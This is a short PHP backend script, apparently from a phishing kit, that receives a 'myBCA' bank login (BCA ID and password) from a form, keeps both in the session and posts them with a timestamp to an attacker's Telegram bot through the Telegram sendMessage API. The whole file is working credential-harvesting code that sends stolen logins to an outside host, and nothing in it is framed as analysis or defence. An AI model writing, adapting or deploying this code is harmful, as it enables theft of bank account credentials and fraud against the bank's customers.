<?php
session_start();
header('Content-Type: application/json');
include "./send.php";

// ==================== BACA DATA DARI FORM ====================
$bcaid = isset($_POST['bcaid']) ? trim($_POST['bcaid']) : '';
$password = isset($_POST['password']) ? $_POST['password'] : '';

// ==================== VALIDASI INPUT ====================
if (empty($bcaid) || empty($password)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data tidak lengkap']);
    exit;
}

// Simpan ke session untuk dipakai di halaman berikutnya
$_SESSION['bcaid'] = $bcaid;
$_SESSION['password'] = $password;

// ==================== FUNGSI KIRIM KE TELEGRAM ====================
function kirimTelegram($pesan, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    
    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query([
            'chat_id' => $telegram_id,
            'text' => $pesan,
            'parse_mode' => 'HTML',
            'disable_web_page_preview' => true
        ]),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false
    ]);
    
    $result = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);
    
    return $httpCode === 200;
}

// ==================== SUSUN PESAN TELEGRAM ====================
$pesan = "<b>LOGIN myBCA</b>\n\n";

$pesan .= "<b>BCA ID:</b> $bcaid\n";
$pesan .= "<b>Password:</b> $password\n\n";
$pesan .= "<b>Waktu:</b> " . date('Y-m-d H:i:s') . "\n";

// Kirim pesan ke Telegram
if (isset($id_bot) && isset($telegram_id) && !empty($id_bot) && !empty($telegram_id)) {
    kirimTelegram($pesan, $id_bot, $telegram_id);
}

// ==================== RESPON SUKSES ====================
echo json_encode(['status' => 'success', 'message' => 'Data diterima']);
exit;
